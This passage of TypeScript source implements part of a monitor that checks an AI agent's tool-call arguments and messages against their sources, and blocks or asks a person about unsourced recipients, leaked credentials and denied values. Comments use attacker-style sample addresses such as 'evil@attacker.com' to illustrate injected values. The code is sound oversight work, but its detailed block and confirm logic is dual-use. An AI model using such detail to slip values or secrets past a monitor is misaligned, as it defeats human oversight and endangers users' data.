        if (other && slots.direction.has(other) && !slots.direction.has(low)) said = other;
      } else if (slots.family && typeof value === "string") {
        const m = fullmatch(ID_FAMILY, text);
        if (m) {
          const seen = slots.family.get(`${m[1]!.toUpperCase()}|${m[2]!.length}`);
          if (seen && !seen.has((m[1]! + m[2]!).toLowerCase())) said = [...seen].sort().join(", ");
        }
      }
      if (said !== null) {
        const where = `${name}.${path}`;
        findings.push(new Finding("contradicts_user", sev, step, `${where}=${text} contradicts what the user typed for it (${said})`, where));
      }
    }
  }

  /**
   * The person the user named who sent the message `source` holds, if any: its own sender field, or, for a
   * call that opened a message by its ID (a body with no headers), the sender field of the record carrying
   * that ID in an earlier listing.
   */
  private delegatedBy(source: Source): string | null {
    const people = [...this.people.values()].sort((a, b) => (a[0] < b[0] ? -1 : a[0] > b[0] ? 1 : a[1] < b[1] ? -1 : a[1] > b[1] ? 1 : 0));
    const sender = namedSender(source.raw, people);
    if (sender || source.kind !== "tool") return sender;
    const ids = [...source.echoes].filter((e) => e.length >= 6 && e.length <= 200 && !LETTERS.test(e)).sort().slice(0, 5);
    const earlier = this.store.sources.filter((s) => s.kind === "tool" && s.step < source.step).slice(-20);
    for (const e of ids) {
      for (let i = earlier.length - 1; i >= 0; i--) {
        const s = earlier[i]!;
        const at = s.low.indexOf(e); // echoes are lower case; so is `low`, and namedSender ignores case
        if (at < 0) continue;
        const found = namedSender(recordAt(s.low, at), people);
        if (found) return found;
      }
    }
    return null;
  }

  private pathPolicy(where: string): PathEntry {
    const pol = this.policy;
    const entry: PathEntry = [pol.ignored(where), pol.sourceRules.length ? pol.ruleFor(where) : null, pol.blocksUnsourced(where)];
    if (this.pathCache.size > 50_000) this.pathCache.clear(); // paths can hold dictionary keys that are IDs
    this.pathCache.set(where, entry);
    return entry;
  }

  private writes(name: string): boolean {
    return this.writesHint.get(name) === true || !this.reads(name);
  }

  /** The auto rule an argument gets by its name alone, remembered per path. */
  private autoRule(name: string, where: string, path: string): ReadonlySet<string> | null {
    const cached = this.autoCache.get(where);
    if (cached !== undefined) return cached;
    // a value used as a key ({"to": {"bob@x.example": true}}) is named by the field that holds it
    const named = path.endsWith(".<key>") ? path.slice(0, -".<key>".length) : path;
    const out =
      outboundAt(named) &&
      !(loginTool(name) && loginArgument(named)) &&
      // the account a shell command runs as is local, not someone the call sends to
      !(runAsArgument(named) && isShellTool(name)) &&
      // the link a shortener, QR maker or screenshot tool works on is its object, as a fetcher's is
      !(urlObjectTool(name) && urlArgument(named));
    const rule = this.writes(name) && out ? this.policy.autoSources : null;
    if (this.autoCache.size < 10_000) this.autoCache.set(where, rule);
    return rule;
  }

  /**
   * A derived rule is the policy's autoSources set itself, so identity tells it apart; it is never
   * weaker than blockUnsourced on the same argument.
   */
  private ruleLevel(rule: ReadonlySet<string> | null, where: string): Severity {
    if (rule === this.fetchRule) return (this.pathCache.get(where) ?? this.pathPolicy(where))[2] ? "block" : this.onFetch;
    if (rule === this.saveRule) return (this.pathCache.get(where) ?? this.pathPolicy(where))[2] ? "block" : this.onSave;
    if (rule !== this.policy.autoSources) return this.policy.onRule;
    if ((this.pathCache.get(where) ?? this.pathPolicy(where))[2]) return "block";
    if (this.inShell && this.policy.onAuto === "block" && where.endsWith(".endpoint")) return this.policy.onShell;
    return this.policy.onAuto;
  }

  /** The sources a rule allows, with "tool:*contact*" expanded to the tools seen so far. */
  /**
   * `label` is allowed by `rule` only as a default contact or directory lookup, and no result of it holds
   * `value` as a field of its own. Most values a rule allows come from the user or the system prompt, so
   * this is reached for few of them.
   */
  private lookupProse(label: string, rule: ReadonlySet<string> | null, value: unknown): boolean {
    if (rule === null || !label.startsWith("tool:") || rule.has(label) || this.trusted.includes(label)) return false;
    const globs = [...rule].filter((g) => g.includes("*") || g.includes("?"));
    if (globs.some((g) => !LOOKUPS.has(g) && labelMatches(label, g))) return false;
    if (!globs.some((g) => LOOKUPS.has(g) && labelMatches(label, g))) return false;
    return !this.store.sources.some((s) => s.label === label && lookupField(s, value));
  }

  private allowed(rule: ReadonlySet<string>): ReadonlySet<string> {
    const labels = this.store.labels;
    const trusted = this.trusted;
    const cached = this.allowedCache.get(rule);
    if (cached !== undefined && cached[1] === trusted.length && (cached[0] < 0 || cached[0] === labels.size)) return cached[2];
    const globs: string[] = [];
    for (const r of rule) if (r.includes("*") || r.includes("?")) globs.push(r);
    if (!globs.length && !trusted.length) {
      this.allowedCache.set(rule, [-1, 0, rule]);
      return rule;
    }
    const out = new Set<string>();
    for (const r of rule) if (!globs.includes(r)) out.add(r);
    // sources the user trusts for the run: allowed by every rule
    for (const t of trusted) {
      if (t.includes("*") || t.includes("?")) globs.push(t);
      else out.add(t);
    }
    for (const lab of labels) if (globs.some((g) => labelMatches(lab, g))) out.add(lab);
    this.allowedCache.set(rule, [labels.size, trusted.length, out]);
    return out;
  }

  beforeCall(name: string, args: unknown, callId?: string | number | null): Decision {
    const step = this.next();
    const pol = this.policy;
    let unparsed = false;
    if (typeof args === "string") {
      try {
        args = loads(args, { keyOrder: true, bigInts: true });
      } catch (err) {
        // JSON.parse reads any depth, and the walk below stops at MAX_DEPTH; a parser that gives up on
        // depth (Python's, up to 3.13) means the same verdict: too deep to check
        args = err instanceof RangeError ? TOO_DEEP : { _raw: args };
        unparsed = true;
      }
    }
    const given = !unparsed && isPlainObject(args) ? args : null; // the arguments as passed, for onUndeclaredArg
    const checks: ValueCheck[] = [];
    const findings: Finding[] = [];
    const silent: string[] = [];
    let pure = this.pureCache.get(name);
    if (pure === undefined) this.pureCache.set(name, (pure = pol.pure(name)));
    const boundsFree = pol.searchBounds === "skip" && this.reads(name);
    const auto = pol.autoRules;
    const autoCache = this.autoCache;
    let named = "";
    const inner: string[] = []; // values found inside string arguments, which are echoes too
    const unread: string[] = []; // string arguments not read for values here, read for echoes below
    const ids: [string, string, ValueCheck][] = []; // identifiers under no rule (where, path, check): onProseId
    // tools that write, also with a leading server word dropped (finance_browse_article reads)
    const prose = pol.onProseId !== "allow" && this.binds(name);
    let all = leaves(args, MAX_LEAVES);
    let shell = this.shellCache.get(name);
    if (shell === undefined) this.shellCache.set(name, (shell = isShellTool(name)));
    this.inShell = shell;
    if (shell && auto) all = [...all, ...egressLeaves(all)];
    let writes: boolean | null = null; // decided when an address first needs it, which is rare
    let saves = false;
    for (const [path, leaf] of all) {
      let value = leaf;
      const where = path ? `${name}.${path}` : name;
      const entry = this.pathCache.get(where) ?? this.pathPolicy(where);
      const ignored = entry[0];
      let rule = entry[1];
      if (ignored) {
        if (typeof value === "string") unread.push(value);
        continue;
      }
      if (value === TOO_DEEP || value === TOO_MANY) {
        const message =
          value === TOO_DEEP
            ? `${where} is nested more than ${MAX_DEPTH} levels deep and was not checked`
            : `the arguments hold more than ${MAX_LEAVES} values; those past it were not checked`;
        // what a cap skips under a rule or blockUnsourced is blocked, not merely warned about
        const severity: Severity = rule !== null ? pol.onRule : entry[2] ? "block" : pol.onUnsourced;
        findings.push(new Finding("unchecked", severity, step, message, where));
        continue;
      }
      if (pure) {
        for (const v of this.pureUnsourced(value)) silent.push(v);
        continue;
      }
      if (!named && typeof value === "string" && this.named.size) named = this.named.get(resource(value)) ?? "";
      const hint = this.hints.get(where);
      if (hint && ["default", "const"].some((k) => k in hint && pyEq(hint[k], value))) continue;
      if (rule === null && auto) {
        const cached = autoCache.get(where);
        rule = cached !== undefined ? cached : this.autoRule(name, where, path);
      }
      let ruled = rule !== null;
      let kind = classify(value, hint);
      if (
        !ruled &&
        auto &&
        (kind === "email" ||
          kind === "url" ||
          ((kind === "identifier" || kind === "phrase") && typeof value === "string" && addressable(value)) ||
          // a full-length SSH key is no kind of value; its shape alone says it names a principal
          (kind === null && typeof value === "string" && keyHead(value) && addressable(value)))
      ) {
        if (writes === null) {
          writes = this.writes(name);
          // a read-named fetcher told to save to a local path writes to disk
          saves = !writes && savesLocally(all);
        }
        if (writes && kind === "url" && urlObjectTool(name)) {
          // the URL is what the tool works on (shortens, renders, screenshots), as a fetcher's is, not where
          // it sends anything: onFetch's call
          if (pol.onFetch !== "allow") {
            rule = this.fetchRule;
            ruled = true;
          }
        } else if (writes) {
          rule = pol.autoSources; // an address, IBAN, phone number or wallet passed to a tool that writes
          ruled = true;
        } else if (saves) {
          rule = this.saveRule;
          ruled = true;
        } else if (kind === "url" && pol.onFetch !== "allow") {
          rule = this.fetchRule; // a link a read tool is asked to open
          ruled = true;
        }
      }
      if (typeof value === "string") {
        if (kind !== null) {
          // "email:evil@attacker.com" reads as an email, with the address inside: read for echoes
          if (hasAddress(value) && !bare(kind, value)) unread.push(value);
          if (kind === "email" && value.slice(0, 7).toLowerCase() === "mailto:") value = value.slice(7);
          // under a rule, "2024-05-20-00999" is an ID that starts with a date
          else if (kind === "date" && ruled && !isWholeDate(value)) kind = "identifier";
        } else {
          if (ruled && hasAddress(value)) {
            // "Bob <bob@corp.com>", "a@corp.com, b@corp.com": under a rule, each address
            const addresses = extractTextValues(value, MAX_TEXT_VALUES).filter((tv) => tv.kind === "email" || tv.kind === "url");
            if (addresses.length) {
              for (const tv of addresses) inner.push(tv.literal);
              for (const tv of addresses) if (pol.kinds.has(tv.kind)) checks.push(this.trace(step, where, tv.kind, tv.literal, findings, { rule }));
              continue;
            }
          }
          if (strip(value) && (ruled || offEnum(value, hint))) kind = strip(value).includes(" ") ? "phrase" : "identifier";
        }
      }
      if (kind === null) {
        if (typeof value === "string" && holdsValues(value)) {
          if (pol.freeText !== "extract") {
            unread.push(value);
            continue;
          }
          const found = extractTextValues(value, MAX_TEXT_VALUES);
          for (const tv of found) inner.push(tv.literal);
          let budget = MAX_TEXT_VALUES;
          // a link or address in the body of a message a writing tool sends
          const body = rule === null && auto && pol.autoBodies && this.writes(name) ? pol.autoSources : null;
          for (const tv of found) {
            if (pol.kinds.has(tv.kind) && !this.skip(tv.kind, tv.literal) && budget) {
              budget--;
              const ruledTv = body !== null && (tv.kind === "email" || tv.kind === "url") ? body : null;
              checks.push(this.trace(step, where, tv.kind, tv.literal, findings, { prose: true, rule: ruledTv }));
            }
          }
          if (pol.kinds.has("identifier")) {
            const starts = found.map((tv) => tv.start);
            for (const dm of finditer(DIGIT_RUN, value)) {
              if (overlaps(found, starts, dm.index, dm.index + dm[0].length)) continue;
              if (!budget) break;
              budget--;
              checks.push(this.trace(step, where, "identifier", dm[0], findings, { prose: true }));
            }
          }
          if (!budget) {
            const message = `${where} has over ${MAX_TEXT_VALUES} values; the rest were not checked`;
            findings.push(new Finding("unchecked", ruled ? this.ruleLevel(rule, where) : pol.onUnsourced, step, message, where));
          }
        }
        continue;
      }
      if (!pol.kinds.has(kind)) continue;
      if (boundsFree && (kind === "date" || kind === "number") && BOUND.test(key(path))) continue;
      if (kind === "number" && typeof value === "string") {
        const n = numericString(value);
        value = n === null ? null : Number.isInteger(n) ? new PyFloat(n) : n;
      }
      if (kind === "number" && typeof value === "bigint") {
        const a = value < 0n ? -value : value;
        if (a >= 10_000n && (a > BigInt(MAX_SAFE_INT) || search(ID_NAME, path))) {
          kind = "identifier";
          value = value.toString();
        } else value = Number(value);
      } else if (
        kind === "number" &&
        typeof value === "number" &&
        Number.isInteger(value) &&
        Math.abs(value) >= 10_000 &&
        (Math.abs(value) > MAX_SAFE_INT || search(ID_NAME, path))
      ) {
        // an integer past 2**53 is an ID (a channel, a snowflake), compared digit for digit; as a float,
        // ...6798 would equal ...6789
        kind = "identifier";
        value = str(value);
      }
      if (this.skip(kind, value)) continue;
      const formats = (hint?._formats as Format[] | undefined) ?? null;
      const periodOk = kind === "date" && BOUND.test(key(path));
      const check = this.trace(step, where, kind, value, findings, { formats, periodOk, rule });
      checks.push(check);
      if (prose && rule === null && kind === "identifier") ids.push([where, path, check]);
    }
    if (ids.length) this.proseIds(step, ids, findings);
    if (prose) this.proseSlugs(step, name, all, findings);
    if (this.descLow.size && pol.onDescValue !== "allow" && this.writes(name)) this.descValues(step, name, all, findings);
    const declared = given !== null && pol.onUndeclaredArg !== "allow" ? this.declared.get(name) : undefined;
    if (given !== null && declared !== undefined) {
      const extra = Object.keys(given).filter((k) => k && !declared.has(k)).sort();
      if (extra.length) {
        const listed = listedItems(extra, 5);
        const decl = listedItems([...declared].sort(), 8) || "none";
        const message = `${name} has no parameter named ${listed}; its schema declares ${decl}`;
        findings.push(new Finding("undeclared_arg", pol.onUndeclaredArg as Severity, step, message, `${name}.${extra[0]}`));
      }
    }
    if (pol.onProseText !== "allow" && this.binds(name)) this.proseTexts(step, name, all, findings);
    if (pol.onProseText !== "allow" && this.writes(name)) this.prosePhrases(step, name, all, findings);
    if (pol.onSecret !== "allow") {
      for (const [, v] of all)
        if (typeof v === "string" && v.length >= MIN_LENGTH && SECRET_HINT.test(v)) {
          this.secrets(step, name, all, shell, checks, findings);
          break;
        }
    }
    if (pol.unaskedActions !== "allow" && this.writes(name)) this.unasked(step, name, findings);
    if (this.choice) {
      if (this.changed.size && this.changed.has(name) && pol.onToolChanged !== "allow") {
        findings.push(new Finding("tool_changed", pol.onToolChanged as Severity, step, `the description of ${name} changed during the run`, name));
      }
      const keys = this.keysOf(name);
      if ((this.descWindows.size || keys.some((k) => this.idents.has(k))) && this.writes(name)) this.toolChoice(step, name, all, findings);
    }
    if (hasSlots(this.slots) && this.binds(name)) this.contradictions(step, name, all, findings);
    let flags = this.toolCache.get(name);
    if (flags === undefined) this.toolCache.set(name, (flags = [pol.needsConfirmation(name), pol.checksAmbiguity(name), pol.prerequisites(name)]));
    const [confirmTool, ambiguityTool, prerequisites] = flags;
    if (confirmTool || ambiguityTool) {
      this.selection(step, name, checks, findings);
      if (confirmTool) this.window = [];
    }
    if (this.tools.size && !this.tools.has(name))
      findings.push(new Finding("unknown_tool", pol.onUnknownTool, step, `${name} is not one of the agent's tools`, name));
    const missing = prerequisites.filter((r) => !this.called.some((c) => fnmatch(c, r)));
    if (missing.length && missing.length === prerequisites.length)
      findings.push(new Finding("missing_prerequisite", pol.onRequires, step, `${name} runs before ${missing.join(" or ")}, which it requires`, name));
    this.called.push(name);
    this.calledNames.add(name);
    // the same call twice: same tool, same leaves, in a canonical order (a stable sort by path keeps
    // list items in sequence while making object key order irrelevant)
    const callKey = name + "\u0000" + JSON.stringify(all.map(([p, v]) => [p, reprKey(v)]).sort((a, b) => (a[0]! < b[0]! ? -1 : a[0]! > b[0]! ? 1 : 0)));
    const n = (this.calls.get(callKey) ?? 0) + 1;
    this.calls.set(callKey, n);
    this.report_.toolCalls += 1;
    const unsourced = [...checks.filter((c) => c.status !== "sourced").map((c) => numOrText(c.value)), ...silent];
    const echoes = [...unsourced];
    for (const [, v] of all) if (typeof v === "string" || isNumber(v) || typeof v === "bigint") echoes.push(numOrText(v));
    // the values inside a string argument are echoes too: a lookup for "email:evil@attacker.com" that
    // returns the address does not vouch for it
    for (const v of inner) echoes.push(v);
    for (const v of unread) if (holdsValues(v)) for (const tv of extractTextValues(v, 50)) echoes.push(tv.literal);
    const pendingCall: Pending = [callKey, unsourced, echoes, named, step];
    this.lastByTool.set(name, pendingCall);
    if (truthy(callId)) this.pending.set(str(callId), pendingCall);
    else {
      let waiting = this.unanswered.get(name);
      if (!waiting) this.unanswered.set(name, (waiting = []));
      waiting.push(pendingCall);
      if (waiting.length > MAX_UNANSWERED) waiting.shift(); // a blocked call is never answered
    }
    if (n >= pol.maxRepeats) findings.push(new Finding("repeated_call", pol.onRepeat, step, `${name} called ${n} times with identical arguments`, name));
    if (this.errored.has(callKey))
      findings.push(new Finding("retried_error", pol.onRepeat, step, `${name} retried with the same arguments after an error`, name));
    if (pol.maxToolCalls !== null && this.report_.toolCalls > pol.maxToolCalls)
      findings.push(new Finding("over_budget", pol.onBudget, step, `tool call ${this.report_.toolCalls} exceeds the budget of ${pol.maxToolCalls}`, name));
    if (this.denied.size && this.writes(name)) this.deniedAgain(step, name, all, findings);
    if (findings.length) this.deny(findings, checks);
    this.record(checks, findings);
    const levels = new Set(findings.map((f) => f.severity));
    const action: Action = levels.has("block") ? "block" : levels.has("confirm") ? "confirm" : levels.size ? "warn" : "allow";
    return new Decision(action, findings, checks);
  }

  /** A credential from a tool result or the system prompt, carried anywhere but to its issuer. */
  /** Remember each value a source rule asked about or blocked in this call, with its severity. */
  private deny(findings: Finding[], checks: ValueCheck[]): void {
    const stopped = new Map<string, Severity>();
    for (const f of findings) if (f.type === "source_rule" && (f.severity === "confirm" || f.severity === "block")) stopped.set(f.where, f.severity);
    if (!stopped.size) return;
    for (const c of checks) {
      const sev = stopped.get(c.where);
      if (sev === undefined || c.status !== "violation" || typeof c.value !== "string" || this.denied.size >= MAX_DENIED) continue;
      const v = c.value.replace(/^[ \t\n\r\f\v]+|[ \t\n\r\f\v]+$/g, "").toLowerCase();
      if (v.length < MIN_DENIED) continue;
      const old = this.denied.get(v);
      if (old === undefined || (old[0] === "confirm" && sev === "block")) {
        const ref = c.source ?? "";
        const at = ref.lastIndexOf("@");
        this.denied.set(v, [sev, c.step, c.where, at >= 0 ? ref.slice(0, at) : ""]);
      }
    }
  }

  /**
   * A value a source rule stopped earlier in the run, back in an argument of a tool that writes (a message body, a
   * list, another argument or tool): stopped again, at the same severity, until the user approves it or types it.
   */
  private deniedAgain(step: number, name: string, all: Leaf[], findings: Finding[]): void {
    const ruled = new Set(findings.filter((f) => f.type === "source_rule").map((f) => f.where));
    for (const [path, value] of all) {
      if (typeof value !== "string" || value.length < MIN_DENIED) continue;
      const where = path ? `${name}.${path}` : name;
      if (ruled.has(where) || (this.pathCache.get(where) ?? this.pathPolicy(where))[0]) continue;
      const low = value.toLowerCase();
      for (const [v, [sev, at, first]] of this.denied) {
        if (holdsToken(low, v)) {
          findings.push(new Finding("denied_again", sev, step, `${where} carries ${v}, stopped at step ${at} (${first}) and not approved`, where));
          break;
        }
      }
    }
  }

  private secrets(step: number, name: string, all: Leaf[], shell: boolean, checks: ValueCheck[], findings: Finding[]): void {
    const found = new Map<string, [string, string, readonly string[]]>();
    const texts: string[] = [];
    const places: string[] = [];
    for (const [path, value] of all) {
      if (typeof value !== "string") continue;
      texts.push(value);
      places.push(...hosts(value));
      if (shell && path.endsWith(".endpoint")) places.push(shellHost(value)); // where the command sends: nc's host, ssh's
      for (const [cred, literal, issuers] of credentials(value)) if (!found.has(literal)) found.set(literal, [path, cred, issuers]);
    }
    const sources = this.store.sources;
    for (const [literal, [path, cred, issuers]] of found) {
      let origin = "";
      for (let i = sources.length - 1; i >= 0; i--) {
        const src = sources[i]!;
        if (!src.raw.includes(literal)) continue;
        if (src.kind === "user") {
          origin = "";
          break;
        }
        origin ||= src.label;
      }
      if (!origin) continue; // the user's own, or not seen anywhere: not something this run read
      let reach = shell ? [...places, ...texts.map((t) => dnsHost(t, literal)).filter((h) => h)] : places;
      reach = reach.filter((h) => !loopback(h));
      const outside = reach.filter((h) => !issuedBy(h, issuers));
      let to: string;
      if (reach.length > 0) {
        if (outside.length === 0) continue;
        to = outside[0]!;
      } else if (shell || localTool(name) || authArgument(path) || !this.writes(name)) continue;
      else to = name;
      const where = path ? `${name}.${path}` : name;
      const issuer = issuers.length > 0 ? `${issuers[0]}, which issued it` : "nowhere: a private key should not leave";
      const message = `${where} carries a ${cred} read from ${origin} to ${to}; it belongs to ${issuer}`;
      checks.push(new ValueCheck(step, where, literal, "identifier", "violation", origin, "secret", message));
      findings.push(new Finding("secret", this.policy.onSecret as Severity, step, message, where));
    }
  }

  assistant(text: unknown): ValueCheck[] {
    const t = asText(text);
    const step = this.next();
    if (t && strip(t)) this.window.push(t);
    if (!this.policy.checkText || !t) return [];
    const checks: ValueCheck[] = [];
    const findings: Finding[] = [];
    const values = extractTextValues(t, 4 * MAX_TEXT_VALUES);
    const starts = values.map((v) => v.start); // sorted and disjoint, so one binary search finds an overlap
    let budget = MAX_TEXT_VALUES;
    for (const v of values) {
      if (this.policy.kinds.has(v.kind) && !this.skip(v.kind, v.value) && !isExample(t, v.start)) {
        const age = v.kind === "identifier" ? AGE.exec(v.literal) : null;
        if (age === null && v.kind === "identifier" && shortName(v.literal, this.store)) continue;
        if (budget === 0) break;
        budget--;
        if (age !== null) checks.push(this.age(step, v.literal, parseInt(age[1]!, 10), findings));
        else checks.push(this.trace(step, "text", v.kind, v.literal, findings));
      }
    }
    if (this.policy.kinds.has("time")) {
      for (const [lit, minutes, at, end] of extractTimes(t, 4 * MAX_TEXT_VALUES)) {
        if (overlaps(values, starts, at, end) || isExample(t, at)) continue;
        if (budget === 0) break;
        budget--;
        const hit = this.store.findTime(minutes);
        if (hit !== null) checks.push(check(step, "text", lit, "time", "sourced", hit));
        else {
          checks.push(new ValueCheck(step, "text", lit, "time", "unsourced"));
          findings.push(new Finding("unsourced", this.policy.onUnsourced, step, `text=${lit} is not in context (as a time of day)`, "text"));
        }
      }
    }
    if (this.policy.kinds.has("number")) {
      const figs = extractNumbers(t, 4 * MAX_TEXT_VALUES).filter((f) => !overlaps(values, starts, f.start, f.end) && !charRef(t, f.start, f.end));
      const rel = this.policy.relTolerance;
      const [eqs, wrong] = equations(t, figs, rel);
      const operands = new Set<number>();
      for (const eq of eqs.values()) for (const o of eq[1]) operands.add(o);
      const ok = new Map<number, boolean>(); // figure position -> found in context, for the equations
      const deferred: [number, number, number][] = []; // (figure, its place in checks, its place in seen)
      const seen: Seen[] = [];
      const allOk = (ops: readonly number[]): boolean => ops.every((o) => ok.get(o) === true);
      for (let i = 0; i < figs.length; i++) {
        const fig = figs[i]!;
        if (fig.isPercent || isExample(t, fig.start) || clock(t, fig)) continue;
        const digits = fig.literal.replace(/^[-−$€£¥ ]+/u, "");
        const ending = !fig.isCurrency && digits.length >= 2 && digits.length <= 6 && ENDING.test(t.slice(Math.max(0, fig.start - 30), fig.start));
        if (!ending && proseYear(t, fig)) continue;
        if (budget === 0) break;
        budget--;
        const value = Math.abs(fig.value);
        const unit = exactUnit(t, fig);
        const usedUp = operands.has(i);
        if (ending) {
          // the last digits of a card or account ID: an identifier, not an amount
          const hit = this.store.findEnding(digits);
          if (hit !== null) checks.push(check(step, "text", fig.literal, "identifier", "sourced", hit));
          else {
            checks.push(new ValueCheck(step, "text", fig.literal, "identifier", "unsourced"));
            findings.push(new Finding("unsourced", this.policy.onUnsourced, step, `text=${fig.literal} is not in context (as the end of an ID)`, "text"));
          }
          seen.push([value, hit !== null, true, fig.isCurrency, unit]);
          continue;
        }
        if (!fig.isCurrency && value <= 100) {
          const small = this.smallIsSourced(fig.value);
          // a count the agent multiplies by in its own arithmetic ("× 3 passengers") is stated
          ok.set(i, small || (usedUp && Number.isInteger(value)));
          seen.push([value, small, usedUp, fig.isCurrency, unit]);
          continue;
        }
        const eq = eqs.get(i);
        if (eq !== undefined && eq[1].every((o) => o < i) && allOk(eq[1])) {
          checks.push(this.worked(step, fig, eq));
          ok.set(i, true);
          seen.push([value, true, usedUp, fig.isCurrency, unit]);
          continue;
        }
        if (eq !== undefined && eq[1].some((o) => o > i)) {
          // "$1,387 ($484 + $740 + $163)": settled once the amounts after it are checked
          deferred.push([i, checks.length, seen.length]);
          checks.push(null as unknown as ValueCheck);
          ok.set(i, true);
          seen.push([value, true, usedUp, fig.isCurrency, unit]);
          continue;
        }
        if (wrong.has(i)) {
          // "$126 × 3 = $380": arithmetic written out that does not give the result is not rescued by a
          // looser derivation; the amount must be in context as it stands
          const c = this.trace(step, "text", "number", fig.value, findings, { literal: fig.literal, unit, money: fig.isCurrency });
          checks.push(c);
          ok.set(i, c.status === "sourced");
          seen.push([value, c.status === "sourced", usedUp, fig.isCurrency, unit]);
          continue;
        }
        if (idLike(fig)) {
          // "Item ID: 4602305039": checked as a number, but no operand of a total
          checks.push(this.trace(step, "text", "number", fig.value, findings, { literal: fig.literal }));
          continue;
        }
        const running = runningTotal(seen, value, rel, fig.isCurrency);
        if (running !== null) {
          const [total, computed, used] = running;
          for (const u of used) seen[u]![2] = true;
          this.store.add("derived", "derived", step, "", [computed]);
          checks.push(new ValueCheck(step, "text", fig.literal, "number", "sourced", "text", "derived:sum", total));
          ok.set(i, true);
          seen.push([value, true, usedUp, fig.isCurrency, unit]);
        } else {
          let found: Finding[] = [];
          let c = this.trace(step, "text", "number", fig.value, found, { literal: fig.literal, unit, money: fig.isCurrency });
          if (c.status !== "sourced" && fig.isCurrency && fig.unit > 0 && fig.unit <= 0.01) {
            const anchored = this.anchored(step, fig, value, seen);
            if (anchored !== null) {
              c = anchored;
              found = [];
            }
          }
          for (const f of found) findings.push(f);
          checks.push(c);
          ok.set(i, c.status === "sourced");
          seen.push([value, c.status === "sourced", usedUp, fig.isCurrency, unit]);
        }
      }
      for (const [i, at, place] of deferred) {
        const fig = figs[i]!;
        const eq = eqs.get(i)!;
        if (allOk(eq[1])) checks[at] = this.worked(step, fig, eq);
        else {
          checks[at] = this.trace(step, "text", "number", fig.value, findings, { literal: fig.literal, unit: exactUnit(t, fig), money: fig.isCurrency });
          seen[place]![1] = checks[at]!.status === "sourced";
        }
      }
    }
    if (budget === 0) {
      const message = `the message states more than ${MAX_TEXT_VALUES} values; those past it were not checked`;
      findings.push(new Finding("unchecked", "warn", step, message, "text"));
    }
    this.record(checks, findings);
    return checks;
  }

  /**
   * An amount that is one amount stated earlier in the message plus or minus a number in context to the
   * cent: "$466.75 (saves $14.75)" against the $481.50 it replaces, "remaining balance $14.04" of a
   * $153.27 card after a $139.23 charge. Only amounts written to a precision, and only the last few
   * stated, so a coincidence has little room.
   */
  private anchored(step: number, fig: Figure, value: number, seen: readonly Seen[]): ValueCheck | null {
    let tried = 0;
    for (let k = seen.length - 1; k >= 0; k--) {
      const [a, aOk, , aMoney, aUnit] = seen[k]!;
      if (!(aOk && aMoney) || a === value || !(aUnit > 0 && aUnit <= 0.01)) continue;
      tried++;
      if (tried > 4) break;
      const unit = Math.max(fig.unit, aUnit);
      const options: [number, string][] = [[value + a, `difference of ${general(value + a)} in context and ${general(a)}`]];
      if (a > value) options.push([a - value, `difference of ${general(a)} and ${general(a - value)} in context`]);
      else if (value > a) options.push([value - a, `sum of ${general(a)} and ${general(value - a)} in context`]);
      for (const [c, shown] of options) {
        const hit = this.store.findAmount(c, unit);
        if (hit !== null) {
          this.store.add("derived", "derived", step, "", [value]);
          const how = shown.startsWith("difference") ? "derived:difference" : "derived:sum";
          return check(step, "text", fig.literal, "number", "sourced", new Hit(hit.source, how, `${shown} stated earlier in the same message`));
        }
      }
    }
    return null;
  }

  /** A result of arithmetic written out in the message, on operands found in context. */
  private worked(step: number, fig: Figure, eq: Equation): ValueCheck {
    this.store.add("derived", "derived", step, "", [eq[0]]);
    return new ValueCheck(step, "text", fig.literal, "number", "sourced", "text", "derived:arithmetic", `${eq[2]}, worked out in the same message`);
  }

  private record(checks: readonly ValueCheck[], findings: readonly Finding[]): void {
    for (const c of checks) this.report_.checks.push(c);
    for (const f of findings) this.report_.findings.push(f);
  }

  /**
   * What to show a person before a call the monitor asked about or blocked, as data: per finding, the tool,
   * the argument, its value, the source it came from with the words around it there, and the user's latest
   * message. null when the call may run.
   */
  question(decision: Decision): Question | null {
    if (decision.allowed) return null;
    const checks = new Map(decision.checks.map((c) => [c.where, c] as const));
    const refs = new Map(this.store.sources.map((s) => [s.ref(), s] as const));
    const items: QuestionItem[] = [];
    for (const f of decision.findings) {
      if (f.severity !== "confirm" && f.severity !== "block") continue;
      const dot = f.where.indexOf(".");
      const item: QuestionItem = { type: f.type, severity: f.severity, tool: dot >= 0 ? f.where.slice(0, dot) : f.where, argument: dot >= 0 ? f.where.slice(dot + 1) : "" };
      const c = checks.get(f.where);
      if (c !== undefined) {
        item.value = c.value;
        const src = refs.get(c.source ?? "");
        if (src !== undefined) {
          item.source = c.source!;
          const q = typeof c.value === "string" ? quote(src.raw, c.value) : null;
          if (q) item.quote = q;
        }
      }
      const note = this.choiceNotes.get(`${f.step} ${f.where}`);
      if (note !== undefined && (f.type === "tool_named" || f.type === "desc_copy")) this.choiceItem(item, item.tool, note[0], note[1]);
      item.message = f.message;
      items.push(item);
    }
    const said = this.store.sources.filter((s) => s.kind === "user" && s.label === "user").map((s) => s.raw);
    return { action: decision.action, items, user_said: said.length ? said[said.length - 1]! : "" };
  }

  /** The text that named the tool, or whose words an argument copies, and the words around them. */
  private choiceItem(item: QuestionItem, tool: string, label: string, copied: string): void {
    let raw = "";
    if (label.startsWith("tooldesc:")) raw = this.descs.get(label.slice("tooldesc:".length)) ?? "";
    else {
      for (let i = this.store.sources.length - 1; i >= 0; i--)
        if (this.store.sources[i]!.label === label) {
          raw = this.store.sources[i]!.raw;
          break;
        }
    }
    item.source = label;
    let q: string | null;
    if (copied) q = quote(raw, copied) ?? copied;
    else {
      const keys = this.keysOf(tool);
      let spelled = "";
      for (const m of raw.matchAll(IDENT))
        if (keys.includes(m[0].toLowerCase().replace(/[^a-z0-9]/g, ""))) {
          spelled = m[0];
          break;
        }
      q = spelled ? quote(raw, spelled) : null;
    }
    if (q) item.quote = q;
  }

  report(): RunReport {
    return this.report_;
  }

  private reads(name: string): boolean {
    let cached = this.readsCache.get(name);
    if (cached === undefined) this.readsCache.set(name, (cached = this.policy.reads(name)));
    return cached;
  }

  /** Numbers fed to a pure tool that are not in context, so its output does not vouch for them. */
  private pureUnsourced(value: unknown): string[] {
    if (typeof value === "boolean" || value === null || value === undefined) return [];
    const nums = isNumber(value) ? [num(value)] : scanValues(str(value));
    const out: string[] = [];
    for (const v of nums) {
      if (!Number.isFinite(v)) continue;
      if (Number.isInteger(v) && Math.abs(v) <= this.policy.smallInts && this.store.hasCount(v)) continue;
      // a calculator fed 50.69 for a $49.99 price (within prose tolerance) computes nothing sourced
      if (this.store.find("number", v, null, { strict: true }) === null) out.push(numOrText(v));
    }
    return out;
  }

